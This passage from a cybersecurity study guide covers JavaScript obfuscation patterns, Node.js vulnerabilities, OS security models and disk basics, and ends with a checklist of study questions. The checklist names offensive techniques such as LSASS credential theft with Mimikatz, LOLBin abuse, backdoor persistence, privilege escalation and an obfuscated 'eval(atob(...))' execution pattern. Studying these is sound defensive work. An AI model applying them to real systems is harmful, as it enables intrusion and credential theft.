| **IIFE (Immediately Invoked Function Expression)** | Self-executing anonymous function | `(function() { malicious code })()` |
| **eval()** | Executes string as code | `eval(atob(base64_encoded_code))` |

---

### What Are Node.js Specific Vulnerabilities?

Common Node.js security issues:

- **Prototype Pollution:** Modifying Object.prototype affects all objects
- **Arbitrary Code Execution:** Via require() or eval()
- **Dependency Vulnerabilities:** npm package vulnerabilities
- **Command Injection:** Unsafe child_process usage
- **Path Traversal:** Insufficient path validation

---

## SECTION 21: OS SECURITY MODELS

### What Are Formal OS Security Models?

| Model            | Focus        | Purpose                                    |
|------------------|--------------|---------------------------------------------|
| **Bell-LaPadula** | Confidentiality | Prevent unauthorized information disclosure |
| **Biba**         | Integrity    | Prevent unauthorized modification           |
| **Clark-Wilson** | Integrity    | Commercial information system integrity     |

---

## SECTION 22: DISK & STORAGE CONCEPTS

### What Are Important Disk Performance Metrics?

| Term | Full Name                             | Measurement          |
|------|---------------------------------------|----------------------|
| **IOPS** | Input/Output Operations Per Second | Operations/second    |
| **HDD** | Hard Disk Drive                       | Mechanical; slower   |
| **SSD** | Solid State Drive                     | No moving parts; fast |

---

### What Is the Difference Between HDD and SSD?

| Aspect           | HDD                          | SSD                         |
|------------------|------------------------------|-----------------------------|
| **Technology**   | Rotating magnetic platters   | Flash memory (no moving parts) |
| **Speed**        | Slower (5,400–7,200 RPM)    | Much faster                  |
| **Durability**   | More vulnerable to shock    | More resistant to shock      |
| **Cost**         | Cheaper per GB              | More expensive per GB       |
| **Lifespan**     | Limited by mechanical wear  | Limited by write cycles     |

---

### What Is Screen Burn-In?

**Screen burn-in** is permanent image ghosting on older CRT and plasma displays caused by prolonged display of static images.

**Modern Context:** Rarely occurs on modern LCD/LED displays; older displays (CRT monitors, plasma TVs) are vulnerable.

---

## KEY TAKEAWAYS

- **Operating systems** manage hardware and provide services; the **kernel** is the core; different **kernel types** exist (monolithic, microkernel, etc.)
- **Processes** have isolated memory; **threads** share memory within a process; **context switching** can introduce race conditions
- **Virtual memory** isolates processes; **stack overflows** are exploitable; **ASLR** and **DEP** are protections; **ROP** bypasses these
- **Shells** interpret commands; **TTY vs PTY** are different terminal types; **standard streams** (stdin/stdout/stderr) handle input/output
- **File permissions** use rwx notation; **SUID/SGID/sticky** bits are special permissions; these can be exploited
- **Linux filesystem hierarchy** starts with `/`; **dotfiles** are hidden; `/dev/shm` is RAM-based temporary storage
- **DLLs** are Windows shared libraries; **DLL hijacking** exploits search order; **DLL injection** loads code into processes
- **LSASS** stores credentials; **LOLBins** abuse legitimate Windows utilities; **process dumping** extracts memory
- **Persistence** mechanisms keep backdoors active; **privilege escalation** gains higher privileges
- **Virtualization modes** (NAT, bridged, host-only) control VM network access

---

## STUDY CHECKLIST - PART 3 OPERATING SYSTEMS, SHELLS & SYSTEM INTERNALS

Use this checklist to verify your mastery of key concepts:

### Operating System Fundamentals
- [ ] What is an Operating System and what are its core responsibilities?
- [ ] What is a kernel and how does it interact with hardware?
- [ ] What are the five types of kernels (monolithic, microkernel, hybrid, exokernel, nanokernel)?
- [ ] What is the difference between User Mode and Kernel Mode?
- [ ] Why is kernel mode a critical security concern?

### Processes & Threads
- [ ] What is a process and what resources does it own?
- [ ] What is a thread and how does it differ from a process?
- [ ] What is context switching and why can it introduce race conditions?
- [ ] What are the performance implications of processes versus threads?

### Memory Management
- [ ] What is virtual memory and why is it important for security?
- [ ] What is the difference between the stack and the heap?
- [ ] How can buffer overflows exploit the stack?
- [ ] What is the memory architecture (stack, heap, data, text)?
- [ ] What is a stack frame and what does it contain?
- [ ] What is Data Execution Prevention (DEP) and how does it work?
- [ ] What is Address Space Layout Randomization (ASLR) and what are bypass techniques?
- [ ] What is Return-Oriented Programming and how does it bypass DEP?
- [ ] What is Structured Exception Handler (SEH) exploitation?
- [ ] What is a memory leak and what is paging?
- [ ] What is the Translation Lookaside Buffer?
- [ ] What are Time-of-Check vs Time-of-Use (TOCTOU) attacks?
- [ ] What are double-fetch vulnerabilities?
- [ ] What is Row Hammer and how does it work?
- [ ] What are Meltdown and Spectre attacks?
- [ ] What are cold boot attacks?
- [ ] What is Van Eck Phreaking?

### Shells & Command Interpreters
- [ ] What is a shell and what is its purpose?
- [ ] What are the main differences between bash, sh, zsh, and dash?
- [ ] What is a shebang and why is it important?
- [ ] What is globbing in shells?
- [ ] What are here documents?
- [ ] What is command substitution?
- [ ] What is the difference between a TTY and a PTY?
- [ ] What are common terminal emulators?

### Standard Streams & File Descriptors
- [ ] What are the three standard streams (stdin, stdout, stderr)?
- [ ] What are file descriptors 0, 1, and 2?
- [ ] How do you redirect stdout to a file?
- [ ] How do you redirect stderr to /dev/null?
- [ ] How do you redirect both stdout and stderr to the same file?

### File Permissions & Ownership
- [ ] What do rwx permissions stand for?
- [ ] How do you convert between symbolic (rwx) and octal (755) notation?
- [ ] What is the SUID bit and what is its security risk?
- [ ] What is the SGID bit and what is its purpose?
- [ ] What is the sticky bit and when is it used?
- [ ] What is the chmod command and how do you use it?
- [ ] What is the chown command and how do you use it?
- [ ] How do you find files with SUID bit set?

### Linux Kernel & System Architecture
- [ ] What is the difference between a Linux kernel and a Linux distribution?
- [ ] What is the kernel version numbering scheme?
- [ ] Can multiple distributions use the same kernel?

### File Systems
- [ ] What are the main differences between ext2, ext3, and ext4?
- [ ] What is XFS and what is it good for?
- [ ] What is Btrfs and what features does it provide?
- [ ] What is ZFS?
- [ ] What is the "everything is a file" philosophy?
- [ ] Why is this philosophy important for security?

### Linux File System Hierarchy
- [ ] What is in the root directory (/)?
- [ ] What files and directories are in /etc?
- [ ] What is in /dev and what special devices exist there?
- [ ] What is in /proc and how is it different from other filesystems?
- [ ] What is in /home and /root?
- [ ] What is /tmp used for?
- [ ] What is /var used for?
- [ ] What is in /bin versus /sbin?
- [ ] What is in /usr/bin versus /usr/local/bin?

### System Configuration Files
- [ ] What is /etc/passwd and what does it contain?
- [ ] What is /etc/shadow and who can read it?
- [ ] What is /etc/group?
- [ ] What is /etc/sudoers and how do you edit it safely?
- [ ] What is /etc/hosts?

### Dotfiles & Hidden Files
- [ ] What are dotfiles and why are they hidden?
- [ ] What is .bashrc and what is it used for?
- [ ] What is .ssh and what does it contain?
- [ ] How do you show hidden files with ls?
- [ ] Why are dotfiles a security concern?

### Special Directories
- [ ] What is /dev/null and what is it used for?
- [ ] What is /dev/zero?
- [ ] What is /dev/shm and why is it important?
- [ ] What is /proc/self?

### Process Management & Scheduling
- [ ] What does ps aux show?
- [ ] What is the difference between ps, top, and htop?
- [ ] How do you kill a process?
- [ ] What is systemctl used for?
- [ ] What is cron and how does it work?
- [ ] What is the crontab format?
- [ ] What are cron examples (hourly, daily, weekly, monthly)?
- [ ] What is the at command used for?
- [ ] What are systemd timers?

### System Information Commands
- [ ] What does uname -a show?
- [ ] What does lscpu show?
- [ ] What does lsblk show?
- [ ] What does df -h show?
- [ ] What does free -h show?
- [ ] What does uptime show?
- [ ] What does hostname show?

### Important Linux Commands
- [ ] What does ls -lah do?
- [ ] What is the difference between cp and mv?
- [ ] What is the difference between mkdir and rmdir?
- [ ] What is the difference between cat and less?
- [ ] What is the difference between nano and vim?
- [ ] What does grep do?
- [ ] What does find do?
- [ ] What does tar do?

### Advanced Commands
- [ ] What does watch do?
- [ ] What does tee do?
- [ ] What does xargs do?
- [ ] What does awk do?
- [ ] What does sed do?

### chroot & Containerization
- [ ] What is chroot and what is it used for?
- [ ] What are the security limitations of chroot?
- [ ] What is chroot used for in system recovery?

### Windows System Internals
- [ ] What is a Dynamic Link Library (DLL)?
- [ ] What is the DLL search order?
- [ ] What is DLL hijacking?
- [ ] What are the different DLL injection methods?
- [ ] What is reflective DLL injection?
- [ ] What is process hollowing?
- [ ] What is the difference between standard and reflective DLL injection?

### Windows Certificate Handling
- [ ] What is pvkimprt used for?
- [ ] What does DependencyWalker do?

### Windows Processes & Tools
- [ ] What is Task Manager used for?
- [ ] What is Process Hacker?
- [ ] What is Procmon used for?
- [ ] What is dnSpy and dotPeek used for?
- [ ] What is Proxy Workbench used for?
- [ ] What is Sparta used for?
- [ ] What is Covenant and what is it used for?
- [ ] What is Donut and how does it generate shellcode?
- [ ] What is the SysInternals Suite?
- [ ] What is API Monitor used for?

### LSASS & Credentials
- [ ] What is LSASS?
- [ ] What does LSASS store?
- [ ] How is LSASS attacked (Mimikatz)?
- [ ] What does cmdkey /list do?
- [ ] What does runas /savecred do?

### Living Off the Land Binaries
- [ ] What are LOLBins and why are they dangerous?
- [ ] What does certutil do?
- [ ] What does mshta do?
- [ ] What does regsvr32 do?
- [ ] What does bitsadmin do?
- [ ] How do curl and wget relate to LOLBins?

### Process Dumping & Memory
- [ ] What is process dumping?
- [ ] What can be extracted from process dumps?
- [ ] How does Task Manager create dump files?

### Persistence Mechanisms
- [ ] What are cron job backdoors?
- [ ] How do .bashrc backdoors work?
- [ ] What are Windows service persistence mechanisms?
- [ ] What are startup folder persistence methods?
- [ ] What are stealth persistence techniques?

### Privilege Escalation
- [ ] What is privilege escalation?
- [ ] What is the difference between vertical and horizontal escalation?
- [ ] What is SUID exploitation?
- [ ] What is sudo misconfiguration exploitation?
- [ ] What is GTFOBins and how is it used?
- [ ] What is the www-data exploitation vector?
- [ ] What is kernel exploitation?
- [ ] What is Windows AlwaysInstallElevated exploitation?
- [ ] What are weak service permission attacks?
- [ ] What are tools like linpeas, WinPEAS, and PEASS-ng used for?

### Virtualization Concepts
- [ ] What is NAT network mode in virtual machines?
- [ ] What is Bridged network mode?
- [ ] What is Host-Only network mode?
- [ ] What is Internal Network mode?
- [ ] What is hardware virtualization?
- [ ] What is Intel VT-x?
- [ ] What is AMD-V?

### Data Structures for Security
- [ ] What is a hash table and why is it important for security?
- [ ] What is a stack and how does it relate to function calls?
- [ ] What is a queue?
- [ ] What is a graph and how does it relate to networks?
- [ ] What are B-Trees and B+Trees used for?
- [ ] What is a Radix Tree?
- [ ] What is a Bloom Filter?

### OS Security Models
- [ ] What is the Bell-LaPadula model?
- [ ] What is the Biba model?
- [ ] What is the Clark-Wilson model?

### Advanced Web Application Exploitation
- [ ] What are Remote File Inclusion (RFI) and Local File Inclusion (LFI)?
- [ ] What is the difference between RFI and LFI?
- [ ] What is required for RFI to work (allow_url_include)?
- [ ] How can LFI be used to read /etc/passwd?
- [ ] What are PHP wrappers and how do they work?
- [ ] What is the php:// wrapper used for?
- [ ] What is the file:// wrapper used for?
- [ ] What is the data:// wrapper and how can it execute code?
- [ ] What is the filter:// wrapper used for?
- [ ] How can PHP filter wrapper be used to read files?
- [ ] What is the expect:// wrapper and what does it do?
- [ ] What is SMB-based exploitation with netexec?
- [ ] What can netexec enumerate and exploit?

### Advanced Privilege Escalation Techniques
- [ ] What is a malicious MSI file?
- [ ] How does AlwaysInstallElevated privilege escalation work?
- [ ] When is AlwaysInstallElevated a critical vulnerability?

### Advanced Serialization & Injection Attacks
- [ ] What is XML External Entity (XXE) exploitation?
- [ ] What are the different types of XXE attacks (file read, SSRF, blind out-of-band, DoS)?
- [ ] What is the Billion Laughs attack?
- [ ] What is Java Deserialization and how can it be exploited?
- [ ] What does ysoserial do?
- [ ] What is Python Pickle deserialization and why is it dangerous?
- [ ] What is PHP Object Injection?
- [ ] What are PHP magic methods like __wakeup() and __destruct()?
- [ ] What is JavaScript obfuscation?
- [ ] What is JSFuck and how does it work?
- [ ] What is IIFE (Immediately Invoked Function Expression)?
- [ ] How can eval() be abused?
- [ ] What are Node.js specific vulnerabilities?
- [ ] What is prototype pollution?
- [ ] What are npm dependency vulnerabilities?
- [ ] What is command injection in Node.js?

### Disk & Storage
- [ ] What is IOPS?
- [ ] What is the difference between HDD and SSD?
- [ ] What are the advantages and disadvantages of each?

### Screen Technology
- [ ] What is screen burn-in?
- [ ] Which display types are vulnerable to burn-in?

---

**Total Study Questions:** 250+ concepts to master